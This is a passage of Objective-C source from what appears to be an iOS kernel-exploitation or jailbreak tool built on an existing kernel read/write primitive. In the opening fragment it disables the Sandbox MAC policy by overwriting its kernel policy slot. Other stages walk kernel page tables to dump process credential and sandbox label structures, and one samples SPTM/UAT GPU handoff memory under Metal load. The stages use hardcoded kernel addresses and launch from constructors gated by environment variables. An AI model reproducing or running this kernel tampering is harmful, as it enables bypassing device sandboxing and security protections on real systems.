                    // Disable Sandbox MAC policy by NULLing its slot in policy_list
                    int rcz = krw_kwrite64_exact(slotAddr, 0);
                    uint64_t rbz = 0; KRead(slotAddr, &rbz, 8);
                    PLog(@"MACOFF NULL sandbox slot rc=%d rb=%#llx -> testing spawns", rcz, rbz);
                    MacOffSpawnTest("sbOff_ps", "/bin/ps", [tmpDir stringByAppendingPathComponent:@"off_ps"]);
                    MacOffSpawnTest("sbOff_jbt", jbtool.UTF8String, [tmpDir stringByAppendingPathComponent:@"off_jbt"]);
                    // restore
                    int rcr = krw_kwrite64_exact(slotAddr, origEntry);
                    uint64_t rbr = 0; KRead(slotAddr, &rbr, 8);
                    PLog(@"MACOFF restored sandbox slot rc=%d rbOK=%d", rcr, rbr == origEntry);
                }
            }
            if (session) krw_kread_bulk_session_end();
            PLog(@"MACOFF ALL DONE");
            UATWriteReport(@"stage3_unpin32.log");
            exit(0);
        }
    });
}
__attribute__((constructor(143)))
static void MacPolicyOffCtor(void){ MacPolicyOffEntry(); }

// ================= SBX Recon: inspect writable sb / extension-set flags vs RO label =================
static int g_sbxSyncFd = -1;
static void SBXSyncLog(NSString *fmt, ...)
{
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    PLog(@"%@", line);
    if (g_sbxSyncFd < 0) {
        NSString *p = [NSTemporaryDirectory() stringByAppendingPathComponent:@"sbx_sync.log"];
        g_sbxSyncFd = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    if (g_sbxSyncFd >= 0) {
        NSData *d = [[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
        if (d && d.length) {
            (void)write(g_sbxSyncFd, d.bytes, d.length);
            fcntl(g_sbxSyncFd, F_FULLFSYNC);
        }
    }
}

// Exact phystokv segment table (24-byte entries: paStart@0, kvBase@8, pageCount u32@0x10)
static int g_segCount = 0;
static uint64_t g_segPAArr[64], g_segKVArr[64], g_segSzArr[64];

static BOOL SBXInitPhysSegments(uint64_t slide)
{
    uint64_t cntPtr = 0, arrPtr = 0;
    if (!KRead(0xfffffe0007efd2d8ULL + slide, &cntPtr, 8)) { SBXSyncLog(@"SBXR seg cntPtr read fail"); return NO; }
    if (!KRead(0xfffffe0007efd2e0ULL + slide, &arrPtr, 8)) { SBXSyncLog(@"SBXR seg arrPtr read fail"); return NO; }
    SBXSyncLog(@"SBXR phystokv globals cntPtr=%#llx arrPtr=%#llx", cntPtr, arrPtr);
    if (!IsKernelPointer(cntPtr) || !IsKernelPointer(arrPtr)) return NO;
    uint32_t cnt = 0;
    if (!KRead(cntPtr, &cnt, 4)) { SBXSyncLog(@"SBXR cnt read fail"); return NO; }
    SBXSyncLog(@"SBXR seg count raw=%u", cnt);
    if (cnt == 0 || cnt > 64) return NO;
    for (uint32_t i = 0; i < cnt; ++i) {
        uint64_t row[3] = {0,0,0};
        if (!KRead(arrPtr + (uint64_t)i*24ULL, row, 24)) { SBXSyncLog(@"SBXR seg row %u read fail", i); return NO; }
        g_segPAArr[i] = row[0];
        g_segKVArr[i] = Strip(row[1]);
        g_segSzArr[i] = ((uint64_t)(uint32_t)(row[2] & 0xffffffffULL)) << 14;
        SBXSyncLog(@"SBXR seg[%u] paStart=%#llx rawKV=%#llx kv=%#llx size=%#llx", i, row[0], row[1], g_segKVArr[i], g_segSzArr[i]);
    }
    g_segCount = (int)cnt;
    return g_segCount > 0;
}

static uint64_t SBXPAToKV(uint64_t pa)
{
    for (int i = 0; i < g_segCount; ++i) {
        if (pa >= g_segPAArr[i] && (pa - g_segPAArr[i]) < g_segSzArr[i]) {
            return g_segKVArr[i] + (pa - g_segPAArr[i]);
        }
    }
    return 0;
}

static uint64_t SBXPhysRead64(uint64_t pa, BOOL *ok)
{
    *ok = NO;
    uint64_t kv = SBXPAToKV(pa);
    if (!kv) return 0;
    uint64_t v = 0;
    if (!KRead(kv, &v, 8)) return 0;
    *ok = YES;
    return v;
}

// Walk page tables by physical address, reading TTEs via physmap (phystokv) mapping
static uint64_t g_krootVA = 0, g_krootPA2 = 0, g_delta = 0;

static uint64_t SBXWalkKva(uint64_t kva, int *apOut)
{
    if (!IsKernelPointer(kva) || !IsKernelPointer(g_krootVA)) return 0;
    uint64_t tva = g_krootVA;
    const uint64_t mask = 0x0000ffffffffc000ULL;
    for (int lvl = 0; lvl < 3; ++lvl) {
        if (!IsKernelPointer(tva)) return 0;
        uint64_t idx = (kva >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
        uint64_t e = 0;
        if (!KRead(tva + idx*8, &e, 8) || (e & 3) != 3) return 0;
        if (lvl < 2) tva = (e & mask) + g_delta;
        else {
            if (apOut) *apOut = (int)((e >> 6) & 3);
            return (e & mask) | (kva & 0x3fffULL);
        }
    }
    return 0;
}

// Read arbitrary kernel VA via its physical PA + linear delta (physmap alias, tag-immune)
static BOOL SBXPhysReadKva(uint64_t kva, void *out, size_t size, uint64_t unused)
{
    uint8_t *dst = (uint8_t *)out;
    size_t done = 0;
    while (done < size) {
        uint64_t cur = kva + done;
        uint64_t paFull = SBXWalkKva(cur, NULL);
        if (!paFull) return NO;
        uint64_t kv = paFull + g_delta;
        size_t chunk = 0x4000ULL - (size_t)((paFull & 0x3fffULL));
        if (chunk > size - done) chunk = size - done;
        SBXSyncLog(@"SBXR PRead kva=%#llx pa=%#llx kv=%#llx sz=%zu", cur, paFull, kv, chunk);
        if (!RawRead(kv, dst + done, chunk)) { SBXSyncLog(@"SBXR PRead fail kv=%#llx", kv); return NO; }
        done += chunk;
    }
    return YES;
}

static uint64_t g_krootPA = 0;

static int SBXFteTypeOfPa(uint64_t paFull)
{
    if (!paFull) return -1;
    uint64_t paPage = paFull & ~0x3fffULL;
    uint64_t fa = 0xfffffdf000000000ULL + ((paPage>>14) - 0x4001293ULL)*16ULL;
    uint64_t w[2] = {0,0};
    if (!RawRead(fa, w, 16)) return -2;
    return (int)((w[0]>>16)&0xff);
}

static void SBXDumpOne(const char *tag, uint64_t proc, const KRWProcessLayout *layout, uint64_t unused)
{
    uint64_t ro=0, cred=0, label=0, sbx=0, set=0;
    SBXPhysReadKva(proc + layout->procROOffset, &ro, 8, 0);
    if (IsKernelPointer(ro)) SBXPhysReadKva(ro + layout->procROCredOffset, &cred, 8, 0);
    if (IsKernelPointer(cred)) SBXPhysReadKva(cred + layout->credLabelOffset, &label, 8, 0);
    if (IsKernelPointer(label)) SBXPhysReadKva(label + layout->labelSandboxOffset, &sbx, 8, 0);
    if (IsKernelPointer(sbx)) SBXPhysReadKva(sbx + 0x10, &set, 8, 0);
    SBXSyncLog(@"SBXR %-12s proc=%#llx cred=%#llx label=%#llx sbx=%#llx set=%#llx", tag, proc, cred, label, sbx, set);

    if (IsKernelPointer(sbx)) {
        uint64_t sw[4] = {0};
        if (SBXPhysReadKva(sbx, sw, 32, 0))
            SBXSyncLog(@"SBXR %-12s sbx[0..3]=%016llx %016llx %016llx %016llx", tag, sw[0],sw[1],sw[2],sw[3]);
    }
    uint64_t paLabel = SBXWalkKva(label, NULL);
    uint64_t paCred = SBXWalkKva(cred, NULL);
    uint64_t paSbx = SBXWalkKva(sbx, NULL);
    uint64_t paSet = SBXWalkKva(set, NULL);
    SBXSyncLog(@"SBXR %-12s PA label=%#llx cred=%#llx sbx=%#llx set=%#llx", tag, paLabel, paCred, paSbx, paSet);
    SBXSyncLog(@"SBXR %-12s FTEtype label=%d cred=%d sbx=%d set=%d",
               tag, SBXFteTypeOfPa(paLabel), SBXFteTypeOfPa(paCred), SBXFteTypeOfPa(paSbx), SBXFteTypeOfPa(paSet));
    if (IsKernelPointer(set) && paSet) {
        uint8_t buf[0xc0]; memset(buf, 0, sizeof buf);
        BOOL ok = SBXPhysReadKva(set, buf, sizeof buf, 0);
        SBXSyncLog(@"SBXR %-12s phys set[0..bf] ok=%d", tag, ok);
        if (ok) {
            uint64_t *w = (uint64_t *)buf;
            SBXSyncLog(@"SBXR %-12s set[0..5]=%016llx %016llx %016llx %016llx %016llx %016llx", tag, w[0],w[1],w[2],w[3],w[4],w[5]);
            SBXSyncLog(@"SBXR %-12s set[18..17] (b0..b8)=%016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                       tag, w[24-6],w[24-5],w[24-4],w[24-3],w[24-2],w[24-1],w[24],w[24]);
        }
    }
}

static void SBXDumpLabelOne(const char *tag, uint64_t proc, const KRWProcessLayout *layout, uint32_t sbSlot)
{
    uint64_t ro=0, cred=0, label=0;
    KReadPtr(proc + layout->procROOffset, &ro);
    if (IsKernelPointer(ro)) KReadPtr(ro + layout->procROCredOffset, &cred);
    if (IsKernelPointer(cred)) KReadPtr(cred + layout->credLabelOffset, &label);
    SBXSyncLog(@"SBXR %-10s proc=%#llx cred=%#llx label=%#llx", tag, proc, cred, label);
    if (!IsKernelPointer(label)) return;
    uint64_t slots[6] = {0};
    for (int s = 0; s < 6; ++s) {
        uint64_t a = label + 8 + (uint64_t)s*8;
        if (!KRead(a, &slots[s], 8)) { SBXSyncLog(@"SBXR %-10s slot %d read fail @%#llx", tag, s, a); break; }
    }
    SBXSyncLog(@"SBXR %-10s l_perpolicy[0..5] @label+8: %016llx %016llx %016llx %016llx %016llx %016llx",
               tag, slots[0], slots[1], slots[2], slots[3], slots[4], slots[5]);
    uint64_t sb = slots[sbSlot < 6 ? sbSlot : 0];
    uint64_t sbClean = Strip(sb);
    SBXSyncLog(@"SBXR %-10s sbSlot=%u sbRaw=%#llx sbClean=%#llx", tag, sbSlot, sb, sbClean);
    if (!IsKernelPointer(sbClean) || sb == 0xffffffffffffffffULL) return;

    uint64_t sbW[6] = {0};
    for (int i = 0; i < 6; ++i) {
        if (!KRead(sbClean + (uint64_t)i*8, &sbW[i], 8)) { SBXSyncLog(@"SBXR %-10s sbW[%d] FAIL @%#llx", tag, i, sbClean+i*8); break; }
    }
    SBXSyncLog(@"SBXR %-10s sb[0..5]=%016llx %016llx %016llx %016llx %016llx %016llx", tag, sbW[0],sbW[1],sbW[2],sbW[3],sbW[4],sbW[5]);

    uint64_t stRaw = sbW[2]; // sb + 0x10
    uint64_t st = Strip(stRaw);
    SBXSyncLog(@"SBXR %-10s stateRaw(sb+0x10)=%#llx stateClean=%#llx", tag, stRaw, st);
    if (!IsKernelPointer(st)) return;
    int offs[] = {0x00, 0x08, 0x10, 0x18, 0x20, 0xc8, 0xd0, 0xd8, 0xe0, 0xe8};
    for (int k = 0; k < 10; ++k) {
        uint64_t a = st + (uint64_t)offs[k];
        uint64_t v = 0;
        SBXSyncLog(@"SBXR %-10s reading state+%#x @%#llx", tag, offs[k], a);
        if (!KRead(a, &v, 8)) { SBXSyncLog(@"SBXR %-10s state+%#x READ_FAIL", tag, offs[k]); break; }
        SBXSyncLog(@"SBXR %-10s state[%#x] = %#018llx%s", tag, offs[k], v,
                   offs[k] == 0xe8 ? (NSString *)[NSString stringWithFormat:@" -> e9bit0=%d", (int)(v & 1)] : @"");
    }
}

static uint64_t g_roMin = 0, g_roMax = 0;

static void SBXDumpLabelOneV12(const char *tag, uint64_t proc, const KRWProcessLayout *layout, uint32_t sbSlot)
{
    uint64_t ro=0, cred=0, label=0, sb=0, state=0;
    KReadPtr(proc + layout->procROOffset, &ro);
    if (IsKernelPointer(ro)) KReadPtr(ro + layout->procROCredOffset, &cred);
    if (IsKernelPointer(cred)) KReadPtr(cred + layout->credLabelOffset, &label);
    if (IsKernelPointer(label)) {
        uint64_t slotRaw = 0;
        KRead(label + 8 + (uint64_t)sbSlot*8, &slotRaw, 8);
        sb = slotRaw; // plain ldr pointer, no PAC per 0xb4543a0
    }
    SBXSyncLog(@"SBXR %-13s label=%#llx sb=%#llx", tag, label, sb);
    if (!IsKernelPointer(sb) || sb == 0xffffffffffffffffULL) return;
    uint64_t stateRaw = 0;
    if (!KRead(sb + 0x10, &stateRaw, 8)) { SBXSyncLog(@"SBXR %-13s state read fail", tag); return; }
    state = Strip(stateRaw);
    SBXSyncLog(@"SBXR %-13s state=%#llx inRO_zone=%d (RO range %#llx-%#llx) sb_inRO=%d label_inRO=%d",
               tag, state, (state >= g_roMin && state < g_roMax) ? 1 : 0, g_roMin, g_roMax,
               (sb >= g_roMin && sb < g_roMax) ? 1 : 0, (label >= g_roMin && label < g_roMax) ? 1 : 0);
    if (!IsKernelPointer(state)) return;
    uint64_t back=0, wD0=0, wE8=0, flags=0;
    KRead(state, &back, 8);
    KRead(state + 0xd0, &wD0, 8);
    KRead(state + 0xe8, &wE8, 8);
    KRead(sb + 8, &flags, 8);
    SBXSyncLog(@"SBXR %-13s backMatch=%d flags=%#llx state[d0]=%#llx state[e8]=%#llx -> byte[e9]=%#x bit0=%d",
               tag, back == sb, flags, wD0, wE8, (unsigned)((wE8 >> 8) & 0xff), (unsigned)((wE8 >> 8) & 1));
}

static void SBXReconEntry(void)
{
    if (getenv("SBX_RECON") == NULL) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            SBXSyncLog(@"SBXR v13 begin pid=%d uid=%d ppid=%d", getpid(), getuid(), getppid());
            EnsureKernelcache();
            if (!EnsureKRW()) { SBXSyncLog(@"SBXR EnsureKRW fail"); exit(2); }
            KRWInfo info = krw_info();
            BOOL session = info.bulkReadWindowSize != 0 && krw_kread_bulk_session_begin() == KRWStatusOK;
            uint64_t slide = info.kernelSlide;
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) exit(3);

            uint64_t head = 0;
            KReadPtr(layout.allproc + slide, &head);
            uint64_t p0=0, p1=0, pself=0;
            uint64_t cur = Strip(head);
            for (int i = 0; IsKernelPointer(cur) && i < 1500; ++i) {
                int32_t p = -1;
                if (!KRead(cur + layout.procPidOffset, &p, 4)) break;
                if (p < 0 || p > 200000) break;
                if (p == 0) p0 = cur;
                if (p == 1) p1 = cur;
                if (p == getpid()) pself = cur;
                if (p0 && p1 && pself) break;
                uint64_t nxt = 0;
                if (!KReadPtr(cur, &nxt) || !IsKernelPointer(nxt) || nxt == cur) break;
                cur = Strip(nxt);
            }
            uint64_t plist[3] = {p0, p1, pself};
            const char *names[3] = {"pid0", "pid1", "self"};
            for (int t = 0; t < 3; ++t) {
                uint64_t pr = plist[t];
                SBXSyncLog(@"SBXR %s proc=%#llx", names[t], pr);
                if (!IsKernelPointer(pr)) continue;
                uint64_t w[16];
                for (int i = 0; i < 16; ++i) { w[i] = 0; KRead(pr + (uint64_t)i*8, &w[i], 8); }
                SBXSyncLog(@"SBXR %s w[0..7] = %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                           names[t], w[0],w[1],w[2],w[3],w[4],w[5],w[6],w[7]);
                SBXSyncLog(@"SBXR %s w[8..15]= %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                           names[t], w[8],w[9],w[10],w[11],w[12],w[13],w[14],w[15]);
            }
            if (session) krw_kread_bulk_session_end();
            krw_transport_quiesce(3000);
            SBXSyncLog(@"SBXR ALL DONE");
            if (g_sbxSyncFd >= 0) close(g_sbxSyncFd);
            exit(0);
        }
    });
}
__attribute__((constructor(144)))
static void SBXReconCtor(void){ SBXReconEntry(); }

// ================= UAT-LIVE (v1): read-only verification of H (gfx-handoff-base) layout + dynamics =================
// Static model (SPTM 27.0 / 24A437, see UAT_STATIC_MODEL_COMPLETE_27_0.md §4):
//   H+0    u64  magic 0x4B1D000000000002 (SPTM bootstrap)
//   H+8    u64  micro_magic mirror
//   H+16   u8   dekker flag[0]   H+17 u8 flag[1]   H+20 u32 turn
//   H+24   u32  firmware active context_id (init 0xFFFF)
//   H+32+24*ctx  flush[ctx] {u32 flush_state, u64 start, u64 size} x65
//   H+1592 u8   powered_off
//   H+1608 u8   b3 verify byte
// This probe is READ-ONLY on H/TTBAT (no writes), monitors H under real Metal load.
// Launch with env UAT_LIVE=1.
static int g_uatLiveFd = -1;
static void UATLiveLine(NSString *fmt, ...)
{
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    if (g_uatLiveFd < 0) {
        NSString *p = DocumentsPath(@"uat_live.log");
        g_uatLiveFd = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    if (g_uatLiveFd >= 0) {
        NSData *d = [[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
        if (d.length) { (void)write(g_uatLiveFd, d.bytes, d.length); fcntl(g_uatLiveFd, F_FULLFSYNC); }
    }
}

static void UATLiveDumpH(uint64_t H, const char *tag)
{
    if (!H) { PLog(@"UATL %s: H=0", tag); return; }
    uint64_t w[32]; memset(w, 0, sizeof w);
    krw_kreadbuf(H, w, 0x100);
    PLog(@"UATL === H dump %s @%#llx ===", tag, H);
    for (int r = 0; r < 8; ++r)
        PLog(@"UATL   H+%03x: %016llx %016llx %016llx %016llx",
             r * 32, w[r*4], w[r*4+1], w[r*4+2], w[r*4+3]);
    uint32_t active = 0, turn = 0;
    uint8_t f0 = 0, f1 = 0, po = 0, b648 = 0;
    krw_kreadbuf(H + 24, &active, 4);
    krw_kreadbuf(H + 16, &f0, 1);
    krw_kreadbuf(H + 17, &f1, 1);
    krw_kreadbuf(H + 20, &turn, 4);
    krw_kreadbuf(H + 1592, &po, 1);
    krw_kreadbuf(H + 1608, &b648, 1);
    PLog(@"UATL %s fields: magic0=%#llx magic8=%#llx flag0=%u flag1=%u turn=%u active_ctx=%#x(%u) powered_off=%u b648=%u",
         tag, w[0], w[1], f0, f1, turn, active, active, po, b648);
    // bytes around 0x630..0x670 (powered_off at 0x638, b648 at 0x648)
    uint64_t t[8]; memset(t, 0, sizeof t);
    krw_kreadbuf(H + 0x630, t, 0x40);
    PLog(@"UATL %s H+0x630..0x670: %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
         tag, t[0], t[1], t[2], t[3], t[4], t[5], t[6], t[7]);
    // flush slots
    int nz = 0;
    for (int ctx = 0; ctx <= 64; ++ctx) {
        uint64_t s[3] = {0, 0, 0};
        krw_kreadbuf(H + 32 + (uint64_t)ctx * 24, s, 24);
        uint32_t st = (uint32_t)s[0];
        uint64_t start = s[1], size = s[2];
        if (st || start || size) {
            PLog(@"UATL %s flush[%02d]: state=%#x start=%#llx size=%#llx", tag, ctx, st, start, size);
            ++nz;
        }
    }
    PLog(@"UATL %s flush nonzero slots=%d", tag, nz);
}

static void UATLiveDumpTTBAT(uint64_t TTBAT, const char *tag)
{
    if (!TTBAT) { PLog(@"UATL %s: TTBAT=0", tag); return; }
    uint64_t w[128]; memset(w, 0, sizeof w);
    krw_kreadbuf(TTBAT, w, sizeof w);
    int valid = 0, nz = 0;
    for (int ctx = 0; ctx < 64; ++ctx) {
        uint64_t d0 = w[ctx*2], d1 = w[ctx*2+1];
        if (!d0 && !d1) continue;
        ++nz;
        int v0 = (int)(d0 & 1), v1 = (int)(d1 & 1);
        if (v0) ++valid;
        PLog(@"UATL %s TTBAT ctx[%02d]: d0=%016llx d1=%016llx v=%d/%d phys0=%#llx phys1=%#llx ctxfield=%u",
             tag, ctx, d0, d1, v0, v1,
             (d0 & 0x3FFFFFFC000ULL), (d1 & 0x3FFFFFFC000ULL),
             (unsigned)((d0 >> 48) & 0x7FFF));
    }
    PLog(@"UATL %s TTBAT nonzero=%d valid0=%d", tag, nz, valid);
}

typedef struct {
    uint64_t H;
    uint64_t TTBAT;
    volatile int stop;
    volatile int stage;
    uint64_t samples;
    uint64_t changes;
    uint64_t ttbatSamples;
    uint64_t ttbatChanges;
} UATLiveSampler;

static void *UATLiveSamplerThread(void *arg)
{
    UATLiveSampler *s = (UATLiveSampler *)arg;
    const size_t span = 0x680;
    uint8_t *buf = calloc(1, span);
    uint8_t *prev = calloc(1, span);
    uint64_t *tb = calloc(128, sizeof(uint64_t));
    uint64_t *tbp = calloc(128, sizeof(uint64_t));
    if (!buf || !prev || !tb || !tbp) return NULL;
    krw_kreadbuf(s->H, prev, span);
    krw_kreadbuf(s->TTBAT, tbp, 128 * sizeof(uint64_t));
    struct timespec t0; clock_gettime(CLOCK_MONOTONIC, &t0);
    int lastStage = -1;
    int maxSamples = 400000;
    while (!__atomic_load_n(&s->stop, __ATOMIC_RELAXED) && s->samples < (uint64_t)maxSamples) {
        int stg = __atomic_load_n(&s->stage, __ATOMIC_RELAXED);
        if (stg != lastStage) {
            lastStage = stg;
            struct timespec tn; clock_gettime(CLOCK_MONOTONIC, &tn);
            double ms = (tn.tv_sec - t0.tv_sec) * 1000.0 + (tn.tv_nsec - t0.tv_nsec) / 1e6;
            UATLiveLine(@"UATL STAGE=%d at %.1fms sample=%llu active=%#x po=%u",
                        stg, ms, (unsigned long long)s->samples,
                        *(uint32_t *)(prev + 0x18), (unsigned)prev[0x638]);
        }
        if (krw_kreadbuf(s->H, buf, span) != 0) { usleep(500); continue; }
        s->samples++;
        // compare fields
        uint32_t actOld = *(uint32_t *)(prev + 0x18), actNew = *(uint32_t *)(buf + 0x18);
        uint32_t turnOld = *(uint32_t *)(prev + 0x14), turnNew = *(uint32_t *)(buf + 0x14);
        uint8_t poOld = prev[0x638], poNew = buf[0x638];
        uint8_t bOld = prev[0x648], bNew = buf[0x648];
        uint8_t fOld[4], fNew[4];
        memcpy(fOld, prev + 0x10, 4); memcpy(fNew, buf + 0x10, 4);
        int changed = 0;
        if (actOld != actNew) { changed = 1; UATLiveLine(@"UATL CHG sample=%llu active_ctx %#x -> %#x", (unsigned long long)s->samples, actOld, actNew); }
        if (poOld != poNew) { changed = 1; UATLiveLine(@"UATL CHG sample=%llu powered_off %u -> %u", (unsigned long long)s->samples, poOld, poNew); }
        if (bOld != bNew) { changed = 1; UATLiveLine(@"UATL CHG sample=%llu b648 %u -> %u", (unsigned long long)s->samples, bOld, bNew); }
        if (turnOld != turnNew) { changed = 1; UATLiveLine(@"UATL CHG sample=%llu turn %u -> %u", (unsigned long long)s->samples, turnOld, turnNew); }
        if (memcmp(fOld, fNew, 4) != 0) { changed = 1; UATLiveLine(@"UATL CHG sample=%llu flags %02x%02x%02x%02x -> %02x%02x%02x%02x", (unsigned long long)s->samples, fOld[0],fOld[1],fOld[2],fOld[3], fNew[0],fNew[1],fNew[2],fNew[3]); }
        // flush slots: only state word is expected to change; check state + start/size
        for (int ctx = 0; ctx <= 64; ++ctx) {
            size_t off = 32 + (size_t)ctx * 24;
            uint32_t sOld, sNew;
            memcpy(&sOld, prev + off, 4); memcpy(&sNew, buf + off, 4);
            if (sOld != sNew) {
                changed = 1;
                uint64_t stOld, stNew, szOld, szNew;
                memcpy(&stOld, prev + off + 8, 8); memcpy(&stNew, buf + off + 8, 8);
                memcpy(&szOld, prev + off + 16, 8); memcpy(&szNew, buf + off + 16, 8);
                UATLiveLine(@"UATL CHG sample=%llu flush[%02d] state %#x -> %#x start %#llx -> %#llx size %#llx -> %#llx",
                            (unsigned long long)s->samples, ctx, sOld, sNew, stOld, stNew, szOld, szNew);
            } else {
                // rare: start/size change without state change
                uint64_t stOld, stNew;
                memcpy(&stOld, prev + off + 8, 8); memcpy(&stNew, buf + off + 8, 8);
                if (stOld != stNew) { changed = 1; UATLiveLine(@"UATL CHG sample=%llu flush[%02d] start %#llx -> %#llx (state=%#x)", (unsigned long long)s->samples, ctx, stOld, stNew, sNew); }
            }
        }
        if (changed) s->changes++;
        memcpy(prev, buf, span);
        // sample TTBAT every 64 samples
        if ((s->samples & 63) == 0) {
            if (krw_kreadbuf(s->TTBAT, tb, 128 * sizeof(uint64_t)) == 0) {
                s->ttbatSamples++;
                int tch = 0;
                for (int i = 0; i < 128; ++i) {
                    if (tb[i] != tbp[i]) {
                        tch = 1;
                        int ctx = i / 2;
                        UATLiveLine(@"UATL TTBATCHG sample=%llu ctx[%02d] q%d %016llx -> %016llx",
                                    (unsigned long long)s->samples, ctx, i & 1, tbp[i], tb[i]);
                    }
                }
                if (tch) { s->ttbatChanges++; memcpy(tbp, tb, 128 * sizeof(uint64_t)); }
            }
        }
        usleep(100);
    }
    free(buf); free(prev); free(tb); free(tbp);
    return NULL;
}

static void UATLiveEntry(void)
{
    if (getenv("UAT_LIVE") == NULL) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"UATL begin pid=%d uid=%d", getpid(), getuid());
            UATLiveLine(@"UATL begin pid=%d", getpid());
            EnsureKernelcache();
            if (!EnsureKRW()) { PLog(@"UATL EnsureKRW fail"); UATLiveLine(@"UATL EnsureKRW fail"); exit(2); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t g[4] = {0,0,0,0};
            for (int i = 0; i < 4; ++i)
                krw_kreadbuf(0xfffffe000b80ec38ULL + (uint64_t)i * 8 + slide, &g[i], 8);
            uint64_t TTBAT = g[2], H = g[3];
            PLog(@"UATL KRW ready slide=%#llx sess=%d globs: ASC=%#llx L2=%#llx TTBAT=%#llx H=%#llx",
                 slide, sess, g[0], g[1], TTBAT, H);
            UATLiveLine(@"UATL KRW ready slide=%#llx sess=%d TTBAT=%#llx H=%#llx", slide, sess, TTBAT, H);
            if (!H) { PLog(@"UATL H null"); exit(2); }
            UATLiveDumpH(H, "STAGE0 idle");
            UATLiveDumpTTBAT(TTBAT, "STAGE0");

            UATLiveSampler smp; memset(&smp, 0, sizeof smp);
            smp.H = H; smp.TTBAT = TTBAT; smp.stage = 0;
            pthread_t th;
            pthread_create(&th, NULL, UATLiveSamplerThread, &smp);

            // ---- Metal load ----
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            PLog(@"UATL MTLDevice: %@", dev.name);
            id<MTLCommandQueue> qs[4] = {nil,nil,nil,nil};
            for (int i = 0; i < 4; ++i) qs[i] = [dev newCommandQueue];
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void spin(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
              "  uint a=0; for(uint i=0;i<300000;++i){a+=i*g;} o[g]=a; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"spin"] error:&err];
            PLog(@"UATL metal ready lib=%d pso=%d", lib != nil, pso != nil);
            __atomic_store_n(&smp.stage, 1, __ATOMIC_RELAXED);
            usleep(150000);

            id<MTLBuffer> bufs[4];
            for (int i = 0; i < 4; ++i)
                bufs[i] = [dev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
            // in-flight submission on queue 0
            id<MTLCommandBuffer> cb0 = [qs[0] commandBuffer];
            id<MTLComputeCommandEncoder> en0 = [cb0 computeCommandEncoder];
            [en0 setComputePipelineState:pso];
            [en0 setBuffer:bufs[0] offset:0 atIndex:0];
            [en0 dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en0 endEncoding]; [cb0 commit];
            __atomic_store_n(&smp.stage, 2, __ATOMIC_RELAXED);
            [cb0 waitUntilCompleted];
            PLog(@"UATL cb0 status=%lu", (unsigned long)cb0.status);
            usleep(100000);

            // concurrent submissions on 4 queues
            __atomic_store_n(&smp.stage, 3, __ATOMIC_RELAXED);
            for (int r = 0; r < 20; ++r) {
                id<MTLCommandBuffer> cbs[4];
                for (int i = 0; i < 4; ++i) {
                    cbs[i] = [qs[i] commandBuffer];
                    id<MTLComputeCommandEncoder> e = [cbs[i] computeCommandEncoder];
                    [e setComputePipelineState:pso];
                    [e setBuffer:bufs[i] offset:0 atIndex:0];
                    [e dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [e endEncoding];
                    [cbs[i] commit];
                }
                for (int i = 0; i < 4; ++i) [cbs[i] waitUntilCompleted];
            }
            PLog(@"UATL 20 rounds x4 queues done");
            usleep(100000);

            // mapping churn: allocate + use + release 4MB shared buffers
            __atomic_store_n(&smp.stage, 4, __ATOMIC_RELAXED);
            for (int r = 0; r < 12; ++r) {
                @autoreleasepool {
                    id<MTLBuffer> big = [dev newBufferWithLength:4*1024*1024 options:MTLResourceStorageModeShared];
                    id<MTLCommandBuffer> cb = [qs[r & 3] commandBuffer];
                    id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
                    [e setComputePipelineState:pso];
                    [e setBuffer:big offset:0 atIndex:0];
                    [e dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [e endEncoding]; [cb commit]; [cb waitUntilCompleted];
                    big = nil;
                }
            }
            PLog(@"UATL mapping churn done");
            usleep(100000);

            // teardown
            __atomic_store_n(&smp.stage, 5, __ATOMIC_RELAXED);
            for (int i = 0; i < 4; ++i) bufs[i] = nil;
            pso = nil; lib = nil; cb0 = nil; en0 = nil;
            for (int i = 0; i < 4; ++i) qs[i] = nil;
            dev = nil;
            usleep(600000);

            __atomic_store_n(&smp.stop, 1, __ATOMIC_RELAXED);
            pthread_join(th, NULL);
            PLog(@"UATL sampler done samples=%llu changes=%llu ttbatSamples=%llu ttbatChanges=%llu",
                 (unsigned long long)smp.samples, (unsigned long long)smp.changes,
                 (unsigned long long)smp.ttbatSamples, (unsigned long long)smp.ttbatChanges);
            UATLiveLine(@"UATL sampler done samples=%llu changes=%llu ttbatSamples=%llu ttbatChanges=%llu",
                        (unsigned long long)smp.samples, (unsigned long long)smp.changes,
                        (unsigned long long)smp.ttbatSamples, (unsigned long long)smp.ttbatChanges);

            UATLiveDumpH(H, "STAGE5 post-teardown");
            UATLiveDumpTTBAT(TTBAT, "STAGE5");
